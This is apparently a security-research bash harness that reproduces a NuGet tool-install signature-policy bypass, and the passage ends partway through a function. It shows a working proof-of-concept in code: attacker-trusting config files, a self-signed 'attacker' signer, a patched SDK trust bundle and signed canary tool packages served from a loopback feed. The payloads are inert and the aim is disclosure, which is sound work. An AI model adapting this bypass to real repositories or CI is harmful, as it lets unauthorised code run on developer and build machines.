#!/usr/bin/env bash
# ESC-36 R3 — round-3 ultra escalation arms for the delegated-verifier NuGet policy root (E143).
#
# Floor (R1, run 49233333445): `dotnet tool install --configfile <policy>` loads the policy in the PARENT
# for source selection, then spawns `dotnet nuget verify --all <nupkg>` with NO --configfile
# (FirstPartyNuGetPackageSigningVerifier.cs:153, pinned dotnet/sdk db54c5ce); the child resolves its own
# policy from its working-directory chain. R2 (run 49244090374) proved the loss is a standing lifecycle
# channel: `dotnet tool update` / `update --all` silently re-acquires a version signed by a publisher
# outside the victim's trustedSigners allow list and the payload runs on the next invocation; a policy
# in repo/eng is invisible to the child while identical bytes at repo/ are discovered.
#
# R3 answers five questions with one-factor arms and paired controls (everything synthetic, inert, loopback):
#   A. P4 BOUNDARY ACROSS COMMON POLICY LAYOUTS (the population/band argument): repo-root policy (protect),
#      same policy with the command run from a nested project dir (ancestor => protect), eng/-style policy
#      from the repo root (invisible), eng/-style policy from a nested dir (sibling => invisible), policy
#      ABOVE the repo root (ancestor => protect), LOWERCASE nuget.config (casing probe), and an ancestor
#      config that is SILENT on policy (does not protect). Also: the runner image's stock user/machine
#      config set (`dotnet nuget config paths`, key-presence only) and an install that runs with the REAL
#      HOME so the stock user config participates.
#   B. LOCAL-TOOL MANIFEST CONSUMER: `dotnet tool update --local` after a legitimate A-signed v1.0.0,
#      with its control (policy discoverable) and its A-signed positive machinery control; then
#      `dotnet tool restore` in a FRESH HOME after the manifest bump (the committed-manifest shape), with
#      its control (root policy); then the routine invocation with a fresh cache (`dotnet esc36life`)
#      to measure whether any single non-dnx command acquires AND runs (P5).
#   C. CI USE, not presence: the bypass-installed payload writes $GITHUB_ENV and $GITHUB_PATH in step 1;
#      a later benign step observes the injected value, runs the injected PATH entry, and (one factor:
#      the job's `permissions: contents: write`) attempts a throwaway ref write with the checkout
#      credential, which it deletes immediately. Read-permission job is the control.
#   D. POPULATION (separate job): sample of widely used .NET repos; count where NuGet.Config lives and
#      whether it carries a signature policy (signatureValidationMode / trustedSigners). Measured on Aeora.
#
# No secret is requested, read, printed, hashed or transmitted. No network call is made by any payload;
# the only loopback traffic is the in-job v3 file feed on 127.0.0.1. The CI credential is used only for
# the throwaway ref create+delete in the ci-write job (RC-recorded, deleted in the same step).
#
# Usage: arms-r3.sh matrix | population | ci-default | ci-write | ci-step2
set -u

MODE="${1:-matrix}"
ARMS_SHA="$(sha256sum "$0" 2>/dev/null | awk '{print $1}')"
REPO_ROOT="$PWD"
WORK="$REPO_ROOT/esc36-r3/work/$MODE"
ORIG_PATH="$PATH"
rm -rf "$WORK"
mkdir -p "$WORK"
cd "$WORK"

say() { printf '\n### %s\n' "$*"; }
nu_codes() { grep -o 'NU[0-9][0-9][0-9][0-9]' "$1" 2>/dev/null | sort -u | tr '\n' ' '; }
have() { command -v "$1" >/dev/null 2>&1 && echo TRUE || echo FALSE; }

say "environment"
echo "ARMS_SH_SHA256=$ARMS_SHA"
echo "ARMS_R3_MODE=$MODE"
echo "HEAD_SHA=${GITHUB_SHA:-unknown}"
echo "JOB_PWD=$WORK"
echo "WORKSPACE=${GITHUB_WORKSPACE:-unknown}"
echo "GIT_VERSION=$(git --version 2>/dev/null || echo none)"
uname -a || true
openssl version || true
id || true
echo "RUNNER_OS=${RUNNER_OS:-unknown} IMAGE=${ImageOS:-unknown} VERSION=${ImageVersion:-unknown}"
echo "REAL_HOME=${HOME:-unset}"

# ---------------------------------------------------------------- SDKs
download_installer() {
  curl -sSL --retry 3 https://dot.net/v1/dotnet-install.sh -o "$WORK/dotnet-install.sh" \
    || echo "INSTALLER_DOWNLOAD_FAILED"
  chmod +x "$WORK/dotnet-install.sh" 2>/dev/null || true
}
install_sdk() { # version
  local v
  v="$1"
  local dir
  dir="$WORK/sdk$(printf '%s' "$v" | cut -d. -f1)"
  [ -x "$WORK/dotnet-install.sh" ] || download_installer
  bash "$WORK/dotnet-install.sh" --version "$v" --install-dir "$dir" --no-path > "$WORK/install-$v.log" 2>&1
  echo "SDK_INSTALL_${v}_RC=$?"
  echo "SDK_INSTALL_DIR_${v}=$dir"
  echo "SDK_INSTALL_DOTNET_PRESENT_${v}=$([ -x "$dir/dotnet" ] && echo TRUE || echo FALSE)"
  tail -2 "$WORK/install-$v.log" 2>/dev/null || true
}
activate_sdk() { export DOTNET_ROOT="$1"; export PATH="$1:$ORIG_PATH"; }
deactivate_sdk() { unset DOTNET_ROOT; export PATH="$ORIG_PATH"; }

# ---------------------------------------------------------------- child-process capture
detect_strace() {
  if ! command -v strace >/dev/null 2>&1; then
    ( sudo apt-get update -qq && sudo apt-get install -y -qq strace ) > "$WORK/apt-strace.log" 2>&1 || true
  fi
  if command -v strace >/dev/null 2>&1 \
     && strace -f -qq -e trace=execve -o "$WORK/strace-probe.log" /bin/true >/dev/null 2>&1 \
     && [ -s "$WORK/strace-probe.log" ]; then
    HAVE_STRACE=1
  else
    HAVE_STRACE=0
  fi
  echo "HAVE_STRACE=$HAVE_STRACE"
}

show_child_execve() { # label log
  local label log n
  label="$1"; log="$2"
  n="$(grep -c -F '"nuget", "verify"' "$log" 2>/dev/null)"
  n="${n:-0}"
  echo "CHILD_VERIFY_EXECVE_LINES_${label}=$n"
  if [ "$n" -gt 0 ] 2>/dev/null; then
    grep -F '"nuget", "verify"' "$log" | sed 's/^/[child-execve] /' | head -3
    echo "CHILD_VERIFY_EXECVE_CONFIGFILE_${label}=$(grep -F '"nuget", "verify"' "$log" | grep -c -F 'configfile')"
  else
    echo "CHILD_VERIFY_EXECVE_${label}=NO_EXEC_CAPTURED"
  fi
}

# ---------------------------------------------------------------- certificates
make_certs() {
  say "synthetic certificates (A allow-listed; B CA-issued publisher; S self-signed attacker publisher)"
  openssl req -x509 -newkey rsa:2048 -nodes -keyout rootCA.key -out rootCA.crt -days 2 \
    -subj "/C=US/O=ESC36 Synthetic Trust/CN=ESC36 Synthetic CA" \
    -addext "basicConstraints=critical,CA:TRUE" \
    -addext "keyUsage=critical,keyCertSign,cRLSign" \
    -addext "subjectKeyIdentifier=hash" > rootCA.log 2>&1
  echo "ROOT_CA_SUBJECT=$(openssl x509 -in rootCA.crt -noout -subject | sed 's/^subject=//')"
  echo "ROOT_CA_SHA256=$(openssl x509 -in rootCA.crt -noout -fingerprint -sha256 | sed 's/^.*=//' | tr -d ':')"

  cat > leaf-ext.cnf <<'EOF'
basicConstraints=critical,CA:FALSE
keyUsage=critical,digitalSignature
extendedKeyUsage=codeSigning
subjectKeyIdentifier=hash
authorityKeyIdentifier=keyid,issuer
EOF

  openssl req -new -newkey rsa:2048 -nodes -keyout keyA.key -out leafA.csr \
    -subj "/C=US/O=ESC36 Synthetic/CN=ESC36 Trusted Configured Signer" > certA.log 2>&1
  openssl x509 -req -in leafA.csr -CA rootCA.crt -CAkey rootCA.key -CAcreateserial \
    -out certA.crt -days 2 -sha256 -extfile leaf-ext.cnf >> certA.log 2>&1
  openssl pkcs12 -export -out certA.pfx -inkey keyA.key -in certA.crt -passout pass:esc36synthetic > pkcs12A.log 2>&1
  echo "CERT_A_SUBJECT=$(openssl x509 -in certA.crt -noout -subject | sed 's/^subject=//')"
  echo "CERT_A_SHA256=$(openssl x509 -in certA.crt -noout -fingerprint -sha256 | sed 's/^.*=//' | tr -d ':')"
  echo "CERT_A_CHAIN_VS_ROOT=$(openssl verify -CAfile rootCA.crt certA.crt 2>&1 | tail -1)"

  openssl req -new -newkey rsa:2048 -nodes -keyout leafB.key -out leafB.csr \
    -subj "/C=US/O=ESC36 Synthetic/CN=ESC36 Publisher B" > leafB.log 2>&1
  openssl x509 -req -in leafB.csr -CA rootCA.crt -CAkey rootCA.key -CAserial rootCA.srl \
    -out leafB.crt -days 2 -sha256 -extfile leaf-ext.cnf >> leafB.log 2>&1
  openssl pkcs12 -export -out leafB.pfx -inkey leafB.key -in leafB.crt -passout pass:esc36synthetic > pkcs12B.log 2>&1
  echo "LEAF_B_SUBJECT=$(openssl x509 -in leafB.crt -noout -subject | sed 's/^subject=//')"
  echo "LEAF_B_SHA256=$(openssl x509 -in leafB.crt -noout -fingerprint -sha256 | sed 's/^.*=//' | tr -d ':')"
  echo "LEAF_B_CHAIN_VS_ROOT=$(openssl verify -CAfile rootCA.crt leafB.crt 2>&1 | tail -1)"

  openssl req -x509 -newkey rsa:2048 -nodes -keyout keyS.key -out certS.crt -days 2 -sha256 \
    -subj "/C=US/O=ESC36 Attacker/CN=ESC36 Attacker Self-Signed Publisher" \
    -addext "basicConstraints=critical,CA:FALSE" \
    -addext "keyUsage=critical,digitalSignature" \
    -addext "extendedKeyUsage=codeSigning" > certS.log 2>&1
  openssl pkcs12 -export -out certS.pfx -inkey keyS.key -in certS.crt -passout pass:esc36synthetic > pkcs12S.log 2>&1
  echo "CERT_S_SUBJECT=$(openssl x509 -in certS.crt -noout -subject | sed 's/^subject=//')"
  echo "CERT_S_SHA256=$(openssl x509 -in certS.crt -noout -fingerprint -sha256 | sed 's/^.*=//' | tr -d ':')"
  echo "CERT_S_CHAIN_VS_ROOT=$(openssl verify -CAfile rootCA.crt certS.crt 2>&1 | tail -1)"

  FP_A="$(openssl x509 -in certA.crt -noout -fingerprint -sha256 | sed 's/^.*=//' | tr -d ':')"
  FP_B="$(openssl x509 -in leafB.crt -noout -fingerprint -sha256 | sed 's/^.*=//' | tr -d ':')"
  FP_S="$(openssl x509 -in certS.crt -noout -fingerprint -sha256 | sed 's/^.*=//' | tr -d ':')"
  echo "FINGERPRINT_TRUSTED_CONFIG=$FP_A"
  echo "FINGERPRINT_PUBLISHER=$FP_B"
  echo "FINGERPRINT_ATTACKER_SELF_SIGNED=$FP_S"
}

# ---------------------------------------------------------------- loopback v3 feed
start_feed() {
  say "loopback v3 feed advertising allRepositorySigned=true"
  PORT=18836
  mkdir -p feedroot/feed feedroot/flatcontainer feedroot/registration
  cat > feedroot/feed/index.json <<EOF
{"version":"3.0.0","resources":[
 {"@id":"http://127.0.0.1:$PORT/flatcontainer/","@type":"PackageBaseAddress/3.0.0"},
 {"@id":"http://127.0.0.1:$PORT/registration/","@type":"RegistrationsBaseUrl/3.6.0"},
 {"@id":"http://127.0.0.1:$PORT/feed/repo-sign.json","@type":"RepositorySignatures/5.0.0"}
]}
EOF
  echo '{"allRepositorySigned":true,"signingCertificates":[]}' > feedroot/feed/repo-sign.json
  python3 -m http.server "$PORT" --bind 127.0.0.1 --directory feedroot > "$WORK/server.log" 2>&1 &
  SERVER_PID=$!
  trap 'kill $SERVER_PID 2>/dev/null || true' EXIT
  for _ in $(seq 1 40); do
    curl -s -o /dev/null "http://127.0.0.1:$PORT/feed/index.json" && break
    sleep 0.25
  done
  echo "FEED_INDEX_HTTP=$(curl -sS -o /dev/null -w '%{http_code}' "http://127.0.0.1:$PORT/feed/index.json")"
  echo "FEED_REPOSIGN_HTTP=$(curl -sS -o /dev/null -w '%{http_code}' "http://127.0.0.1:$PORT/feed/repo-sign.json")"
  echo "FEED_REPOSIGN_BODY=$(cat feedroot/feed/repo-sign.json)"
}

publish_version() { # pkgid version nupkg
  local pkgid ver nupkg lid
  pkgid="$1"; ver="$2"; nupkg="$3"
  lid="$(printf '%s' "$pkgid" | tr 'A-Z' 'a-z')"
  mkdir -p "feedroot/flatcontainer/$lid/$ver" "feedroot/registration/$lid"
  cp "$nupkg" "feedroot/flatcontainer/$lid/$ver/$lid.$ver.nupkg"
  unzip -p "$nupkg" '*.nuspec' > "feedroot/flatcontainer/$lid/$ver/$lid.nuspec" 2>/dev/null || true
  python3 - "$lid" "$pkgid" "$ver" "$PORT" "$WORK/feedroot" <<'PY'
import json, os, sys
lid, pkgid, ver, port, root = sys.argv[1:6]
flat = os.path.join(root, "flatcontainer", lid)
reg = os.path.join(root, "registration", lid)
os.makedirs(reg, exist_ok=True)
versions = sorted(
    [d for d in os.listdir(flat) if os.path.isdir(os.path.join(flat, d))],
    key=lambda v: tuple(int(x) for x in v.split('-')[0].split('.')))
base = f"http://127.0.0.1:{port}"
items = []
for v in versions:
    cat = f"{base}/registration/{lid}/{v}.json"
    entry = {"@id": cat,
             "catalogEntry": {"@id": cat, "id": pkgid, "version": v, "listed": True},
             "packageContent": f"{base}/flatcontainer/{lid}/{v}/{lid}.{v}.nupkg"}
    items.append(entry)
    with open(os.path.join(reg, f"{v}.json"), "w") as f:
        json.dump({"@id": cat, "id": pkgid, "version": v, "listed": True,
                   "packageContent": entry["packageContent"]}, f)
page = {"@id": f"{base}/registration/{lid}/page1.json", "count": len(items),
        "lower": versions[0], "upper": versions[-1], "items": items}
with open(os.path.join(reg, "page1.json"), "w") as f:
    json.dump(page, f)
with open(os.path.join(reg, "index.json"), "w") as f:
    json.dump({"@id": f"{base}/registration/{lid}/index.json", "count": 1,
               "items": [page]}, f)
with open(os.path.join(flat, "index.json"), "w") as f:
    json.dump({"versions": versions}, f)
print(f"REGISTRATION_{pkgid}_VERSIONS={','.join(versions)}")
PY
  echo "FEED_NUPKG_${pkgid}_${ver}_HTTP=$(curl -sS -o /dev/null -w '%{http_code}' "http://127.0.0.1:$PORT/flatcontainer/$lid/$ver/$lid.$ver.nupkg")"
}

# ---------------------------------------------------------------- trust bundle patch + restore
patch_bundle() {
  local root label sdkdir bundle
  root="$1"; label="$2"
  sdkdir="$(ls -d "$root"/sdk/*/ 2>/dev/null | head -1)"
  bundle="$sdkdir/trustedroots/codesignctl.pem"
  mkdir -p "$sdkdir/trustedroots"
  if [ -f "$bundle" ]; then
    cp "$bundle" "$bundle.orig"
    echo "BUNDLE_${label}_ORIG_SHA256=$(sha256sum "$bundle.orig" | awk '{print $1}')"
    echo "BUNDLE_${label}_ORIG_CERTS=$(grep -c 'BEGIN CERTIFICATE' "$bundle.orig")"
  else
    : > "$bundle"
    cp "$bundle" "$bundle.orig"
    echo "BUNDLE_${label}_ORIG_SHA256=none"
    echo "BUNDLE_${label}_ORIG_CERTS=0"
  fi
  printf '\n' >> "$bundle"
  cat rootCA.crt >> "$bundle"
  echo "BUNDLE_${label}_PATH=$bundle"
  echo "BUNDLE_${label}_PATCHED_SHA256=$(sha256sum "$bundle" | awk '{print $1}')"
  echo "BUNDLE_${label}_PATCHED_CERTS=$(grep -c 'BEGIN CERTIFICATE' "$bundle")"
  echo "BUNDLE_${label}_LEAFB_VERIFY_VS_BUNDLE=$(openssl verify -CAfile "$bundle" leafB.crt 2>&1 | tail -1)"
}
restore_bundle() {
  local root label sdkdir bundle
  root="$1"; label="$2"
  sdkdir="$(ls -d "$root"/sdk/*/ 2>/dev/null | head -1)"
  bundle="$sdkdir/trustedroots/codesignctl.pem"
  if [ -f "$bundle.orig" ]; then cp "$bundle.orig" "$bundle"; fi
  echo "BUNDLE_${label}_RESTORED_SHA256=$(sha256sum "$bundle" | awk '{print $1}')"
  echo "BUNDLE_${label}_RESTORED_CERTS=$(grep -c 'BEGIN CERTIFICATE' "$bundle" 2>/dev/null)"
}

# ---------------------------------------------------------------- config writers
write_policy() { # dir — the victim's policy (require + authorised signer A + feed source)
  mkdir -p "$1"
  cat > "$1/NuGet.Config" <<EOF
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <config>
    <add key="signatureValidationMode" value="require" />
  </config>
  <packageSources>
    <clear />
    <add key="esc36feed" value="http://127.0.0.1:$PORT/feed/index.json" allowInsecureConnections="true" />
  </packageSources>
  <trustedSigners>
    <author name="ESC36 Trusted Configured Signer">
      <certificate fingerprint="$FP_A" hashAlgorithm="SHA256" allowUntrustedRoot="true" />
    </author>
  </trustedSigners>
</configuration>
EOF
}
write_attacker() { # dir fingerprint — attacker-authored config in the CWD chain trusting S
  mkdir -p "$1"
  cat > "$1/NuGet.Config" <<EOF
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <config>
    <add key="signatureValidationMode" value="require" />
  </config>
  <packageSources>
    <clear />
  </packageSources>
  <trustedSigners>
    <author name="ESC36 Attacker-Selected Signer">
      <certificate fingerprint="$2" hashAlgorithm="SHA256" allowUntrustedRoot="true" />
    </author>
  </trustedSigners>
</configuration>
EOF
}
write_victim_sources() { # dir — the common repo-shaped victim config: sources only, silent on signature policy
  mkdir -p "$1"
  cat > "$1/NuGet.Config" <<EOF
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <packageSources>
    <clear />
    <add key="esc36feed" value="http://127.0.0.1:$PORT/feed/index.json" allowInsecureConnections="true" />
  </packageSources>
</configuration>
EOF
}

# ---------------------------------------------------------------- ancestry / store / manifest helpers
chain_cfgs() { # dir — every NuGet.Config / nuget.config from dir to / (the child's discovery set, names only)
  local d out
  out=""
  d="$(cd "$1" 2>/dev/null && pwd)" || { echo "none"; return; }
  while :; do
    [ -f "$d/NuGet.Config" ] && out="$out$d/NuGet.Config "
    [ -f "$d/nuget.config" ] && out="$out$d/nuget.config "
    [ "$d" = "/" ] && break
    d="$(dirname "$d")"
  done
  printf '%s' "${out:-none}"
}
policy_in_chain() { # dir cfg — is the exact policy file discoverable from dir upward?
  local d psha
  psha="$(sha256sum "$2" | awk '{print $1}')"
  d="$(cd "$1" 2>/dev/null && pwd)" || { echo FALSE; return; }
  while :; do
    if [ -f "$d/NuGet.Config" ] && [ "$(sha256sum "$d/NuGet.Config" | awk '{print $1}')" = "$psha" ]; then
      echo TRUE; return
    fi
    if [ -f "$d/nuget.config" ] && [ "$(sha256sum "$d/nuget.config" | awk '{print $1}')" = "$psha" ]; then
      echo TRUE; return
    fi
    [ "$d" = "/" ] && break
    d="$(dirname "$d")"
  done
  echo FALSE
}
store_list() { # toolpath
  find "$WORK/$1/.store" -mindepth 2 -maxdepth 2 -type d 2>/dev/null \
    | awk -F/ '$(NF-1)!=".stage" {printf "%s@%s ", $(NF-1), $NF}'
}
manifest_line() { # dir (repo root) — one-line manifest readout (no secrets in a manifest)
  local f
  f="$1/.config/dotnet-tools.json"
  if [ -f "$f" ]; then
    echo "VER=$(sed -n 's/.*"version": *"\([^"]*\)".*/\1/p' "$f" | head -1) SHA256=$(sha256sum "$f" | awk '{print $1}') JSON=$(tr -d ' \n' < "$f" | head -c 250)"
  else
    echo "ABSENT"
  fi
}
cfg_paths() { # label dir — the effective settings file set from that directory (same Settings machinery)
  local label dir out rc
  label="$1"; dir="$2"
  mkdir -p "$dir"
  out="$(cd "$dir" && dotnet nuget config paths 2>&1)"
  rc=$?
  echo "CFGPATHS_${label}_RC=$rc"
  echo "CFGPATHS_${label}_LIST=$(printf '%s' "$out" | tr '\n' '|')"
  echo "CFGPATHS_${label}_EXISTING=$(printf '%s\n' "$out" | while IFS= read -r p; do [ -n "$p" ] && [ -e "$p" ] && echo x; done | wc -l | tr -d ' ')"
}

# ---------------------------------------------------------------- package construction
tool_project() { # dir pkgid version tfm cmd payload-tag
  local dir pkgid ver tfm cmd tag
  dir="$1"; pkgid="$2"; ver="$3"; tfm="$4"; cmd="$5"; tag="$6"
  mkdir -p "$dir"
  cat > "$dir/$pkgid.csproj" <<EOF
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup>
    <OutputType>Exe</OutputType>
    <TargetFramework>$tfm</TargetFramework>
    <PackAsTool>true</PackAsTool>
    <ToolCommandName>$cmd</ToolCommandName>
    <PackageId>$pkgid</PackageId>
    <Version>$ver</Version>
    <Nullable>enable</Nullable>
    <AssemblyName>$cmd</AssemblyName>
  </PropertyGroup>
</Project>
EOF
  cat > "$dir/Program.cs" <<EOF
// ESC-36 R3 synthetic tool: inert canary, one line + one marker file, no network, no other writes.
using System;
using System.IO;

Console.WriteLine("ESC36_SYNTHETIC_TOOL_EXECUTED");
Console.WriteLine("ESC36_PAYLOAD_TAG=$tag");
string marker = Environment.GetEnvironmentVariable("ESC36_MARKER") ?? "esc36-marker.txt";
File.WriteAllText(marker, "ESC36_SYNTHETIC_TOOL_EXECUTED $tag " + DateTime.UtcNow.ToString("O") + "\n");
Console.WriteLine("ESC36_MARKER_WRITTEN=" + marker);
EOF
}
pack_pkg() { # dir outdir
  local dir out
  dir="$1"; out="$2"
  dotnet pack "$dir" -c Release -o "$out" --nologo > "pack.$out.log" 2>&1
  echo "PACK_${out}_RC=$?"
  tail -2 "pack.$out.log" 2>/dev/null || true
}
sign_pkg() { # pfx outdir nupkg tag — echoes the signed nupkg path; RC line to stderr
  local pfx out nupkg tag rc
  pfx="$1"; out="$2"; nupkg="$3"; tag="$4"
  mkdir -p "$out"
  dotnet nuget sign "$nupkg" --certificate-path "$pfx" --certificate-password esc36synthetic \
    --allow-untrusted-root --output "$out" > "sign.$tag.log" 2>&1
  rc=$?
  echo "SIGN_${tag}_RC=$rc" >&2
  ls "$out"/*.nupkg 2>/dev/null | head -1
}

# ---------------------------------------------------------------- global-tool-path install (P4 layout arms)
install_arm() { # label kind pkgid cwd cfgpath(NONE|path) tp shim
  local label kind pkgid cwd cfg tp shim
  label="$1"; kind="$2"; pkgid="$3"; cwd="$4"; cfg="$5"; tp="$6"; shim="$7"
  local homedir gpf marker log stracefile rc
  homedir="$WORK/home-$kind-$label"; gpf="$WORK/gpf-$kind-$label"
  marker="$WORK/marker-$kind-$label.txt"; log="install.$kind.$label.log"
  stracefile="$WORK/execve.V.$kind.$label.log"
  mkdir -p "$homedir" "$gpf" "$cwd"
  rm -rf "$WORK/$tp"; rm -f "$stracefile" "$marker"
  local -a cmd=(dotnet tool install --tool-path "$WORK/$tp" "$pkgid" --version 1.0.0 --no-cache)
  [ "$cfg" = "NONE" ] || cmd+=(--configfile "$cfg")
  if [ "$HAVE_STRACE" = "1" ]; then
    ( cd "$cwd" && HOME="$homedir" NUGET_PACKAGES="$gpf" DOTNET_CLI_TELEMETRY_OPTOUT=1 \
      strace -f -qq -e trace=execve -s 500 -o "$stracefile" "${cmd[@]}" ) > "$log" 2>&1
  else
    ( cd "$cwd" && HOME="$homedir" NUGET_PACKAGES="$gpf" DOTNET_CLI_TELEMETRY_OPTOUT=1 \
      "${cmd[@]}" ) > "$log" 2>&1
  fi
  rc=$?
  echo "INSTALL_${kind}_${label}_RC=$rc"
  echo "INSTALL_${kind}_${label}_PKGID=$pkgid"
  echo "INSTALL_${kind}_${label}_CWD=$cwd"
  echo "INSTALL_${kind}_${label}_CWD_REAL=$(cd "$cwd" && pwd)"
  echo "INSTALL_${kind}_${label}_CFG_ARG=$cfg"
  if [ "$cfg" = "NONE" ]; then
    echo "INSTALL_${kind}_${label}_CFG_SHA256=none"
    echo "INSTALL_${kind}_${label}_POLICY_IN_ANCESTOR_CHAIN=NA"
  else
    echo "INSTALL_${kind}_${label}_CFG_SHA256=$(sha256sum "$cfg" | awk '{print $1}')"
    echo "INSTALL_${kind}_${label}_POLICY_IN_ANCESTOR_CHAIN=$(policy_in_chain "$cwd" "$cfg")"
  fi
  echo "INSTALL_${kind}_${label}_CHAIN_CFG_FILES=$(chain_cfgs "$cwd")"
  echo "INSTALL_${kind}_${label}_NU_CODES=$(nu_codes "$log")"
  echo "INSTALL_${kind}_${label}_SHIM_EXISTS=$([ -x "$WORK/$tp/$shim" ] && echo TRUE || echo FALSE)"
  echo "---BEGIN_INSTALL_${kind}_${label}_LOG---"
  cat "$log" 2>/dev/null || true
  echo "---END_INSTALL_${kind}_${label}_LOG---"
  if [ -x "$WORK/$tp/$shim" ]; then
    ( cd "$cwd" && HOME="$homedir" NUGET_PACKAGES="$gpf" DOTNET_CLI_TELEMETRY_OPTOUT=1 \
      ESC36_MARKER="$marker" "$WORK/$tp/$shim" ) > "install.run.$kind.$label.log" 2>&1
    echo "INSTALL_${kind}_${label}_SHIM_RUN_RC=$?"
    echo "INSTALL_${kind}_${label}_PAYLOAD_TAG=$(grep -o 'ESC36_PAYLOAD_TAG=[A-Z0-9_]*' "install.run.$kind.$label.log" 2>/dev/null | tail -1)"
    echo "INSTALL_${kind}_${label}_MARKER_EXISTS=$([ -f "$marker" ] && echo TRUE || echo FALSE)"
  fi
  if [ -s "$stracefile" ]; then
    show_child_execve "V_${kind}_${label}" "$stracefile"
  else
    echo "EXECVE_V_${kind}_${label}_UNAVAILABLE=TRUE"
  fi
}

install_arm_realhome() { # label kind pkgid cwd cfgpath(NONE|path) tp shim — stock user config participates
  local label kind pkgid cwd cfg tp shim
  label="$1"; kind="$2"; pkgid="$3"; cwd="$4"; cfg="$5"; tp="$6"; shim="$7"
  local gpf marker log rc
  gpf="$WORK/gpf-$kind-$label"; marker="$WORK/marker-$kind-$label.txt"; log="install.$kind.$label.log"
  mkdir -p "$gpf" "$cwd"
  rm -rf "$WORK/$tp"; rm -f "$marker"
  local -a cmd=(dotnet tool install --tool-path "$WORK/$tp" "$pkgid" --version 1.0.0 --no-cache)
  [ "$cfg" = "NONE" ] || cmd+=(--configfile "$cfg")
  ( cd "$cwd" && NUGET_PACKAGES="$gpf" DOTNET_CLI_TELEMETRY_OPTOUT=1 "${cmd[@]}" ) > "$log" 2>&1
  rc=$?
  echo "INSTALL_${kind}_${label}_RC=$rc"
  echo "INSTALL_${kind}_${label}_HOME=${HOME:-unset}"
  echo "INSTALL_${kind}_${label}_CWD=$cwd"
  echo "INSTALL_${kind}_${label}_CFG_ARG=$cfg"
  echo "INSTALL_${kind}_${label}_CHAIN_CFG_FILES=$(chain_cfgs "$cwd")"
  echo "INSTALL_${kind}_${label}_USER_CFG_IN_CHAIN=$(chain_cfgs "$cwd" | grep -c '/\.nuget/NuGet/NuGet\.Config' || true)"
  echo "INSTALL_${kind}_${label}_NU_CODES=$(nu_codes "$log")"
  echo "INSTALL_${kind}_${label}_SHIM_EXISTS=$([ -x "$WORK/$tp/$shim" ] && echo TRUE || echo FALSE)"
  echo "---BEGIN_INSTALL_${kind}_${label}_LOG---"
  cat "$log" 2>/dev/null || true
  echo "---END_INSTALL_${kind}_${label}_LOG---"
  if [ -x "$WORK/$tp/$shim" ]; then
    ( cd "$cwd" && NUGET_PACKAGES="$gpf" DOTNET_CLI_TELEMETRY_OPTOUT=1 \
      ESC36_MARKER="$marker" "$WORK/$tp/$shim" ) > "install.run.$kind.$label.log" 2>&1
    echo "INSTALL_${kind}_${label}_SHIM_RUN_RC=$?"
    echo "INSTALL_${kind}_${label}_PAYLOAD_TAG=$(grep -o 'ESC36_PAYLOAD_TAG=[A-Z0-9_]*' "install.run.$kind.$label.log" 2>/dev/null | tail -1)"
  fi
}

# ---------------------------------------------------------------- runner-image user/machine config probe
user_cfg_probe() { # label
  local label p out rc
  label="$1"
  echo "USERCFG_${label}_REAL_HOME=${HOME:-unset}"
  echo "USERCFG_${label}_REAL_HOME_IS_RUNNER=$([ "${HOME:-}" = "/home/runner" ] && echo TRUE || echo FALSE)"
  for p in "$HOME/.nuget/NuGet/NuGet.Config" "$HOME/.config/NuGet/NuGet.Config" \
           "/etc/opt/NuGet/Config/NuGet.Config" "/etc/NuGet/Config/NuGet.Config" \
           "/usr/local/share/NuGet/Config/NuGet.Config" "$HOME/.nuget/NuGet/nuget.config"; do
    if [ -f "$p" ]; then
      echo "USERCFG_${label}_PATH=$p"
      echo "USERCFG_${label}_EXISTS=TRUE SIZE=$(wc -c < "$p") SHA256=$(sha256sum "$p" | awk '{print $1}')"
      echo "USERCFG_${label}_KEYS=signatureValidationMode:$(grep -c 'signatureValidationMode' "$p" 2>/dev/null || true) trustedSigners:$(grep -c 'trustedSigners' "$p" 2>/dev/null || true) packageSourceCredentials:$(grep -c 'packageSourceCredentials' "$p" 2>/dev/null || true) clear:$(grep -c '<clear' "$p" 2>/dev/null || true) addSource:$(grep -c '<add key=' "$p" 2>/dev/null || true)"
    else
      echo "USERCFG_${label}_PATH=$p"
      echo "USERCFG_${label}_EXISTS=FALSE"
    fi
  done
  mkdir -p "neutral-user-$label"
  out="$(cd "neutral-user-$label" && dotnet nuget config paths 2>&1)"
  rc=$?
  echo "USERCFG_${label}_PATHS_RC=$rc"
  echo "USERCFG_${label}_PATHS_LIST=$(printf '%s' "$out" | tr '\n' '|')"
}

# ---------------------------------------------------------------- local tool manifest arms
lt_base() { # label repo — dotnet new tool-manifest + local install of v1.0.0 (A-signed) with parent cfg
  local label repo homedir gpf log
  label="$1"; repo="$2"
  homedir="$WORK/home-lt-upd-$label"; gpf="$WORK/gpf-lt-upd-$label"
  log="lt.base.$label.log"
  mkdir -p "$WORK/$repo" "$homedir" "$gpf"
  ( cd "$WORK/$repo" && HOME="$homedir" NUGET_PACKAGES="$gpf" DOTNET_CLI_TELEMETRY_OPTOUT=1 \
    dotnet new tool-manifest --force ) > "lt.manifest.$label.log" 2>&1
  echo "LT_MANIFEST_${label}_RC=$?"
  ( cd "$WORK/$repo" && HOME="$homedir" NUGET_PACKAGES="$gpf" DOTNET_CLI_TELEMETRY_OPTOUT=1 \
    dotnet tool install --local "$PKG_LIFE" --version 1.0.0 --no-cache \
      --configfile "$WORK/cfgs/parent-$TRAIN/NuGet.Config" ) > "$log" 2>&1
  echo "LT_BASE_${label}_RC=$?"
  echo "LT_BASE_${label}_NU_CODES=$(nu_codes "$log")"
  echo "LT_BASE_${label}_MANIFEST=$(manifest_line "$WORK/$repo")"
  echo "---BEGIN_LT_BASE_${label}_LOG---"
  cat "$log" 2>/dev/null || true
  echo "---END_LT_BASE_${label}_LOG---"
  ( cd "$WORK/$repo" && HOME="$homedir" NUGET_PACKAGES="$gpf" DOTNET_CLI_TELEMETRY_OPTOUT=1 \
    ESC36_MARKER="$WORK/marker-lt-base-$label.txt" dotnet tool run esc36life ) > "lt.base.run.$label.log" 2>&1
  echo "LT_BASE_${label}_RUN_RC=$?"
  echo "LT_BASE_${label}_PAYLOAD_TAG=$(grep -o 'ESC36_PAYLOAD_TAG=[A-Z0-9_]*' "lt.base.run.$label.log" 2>/dev/null | tail -1)"
}

lt_update() { # label repo cfg(NONE|path) targetver
  local label repo cfg tver homedir gpf log stracefile rc marker
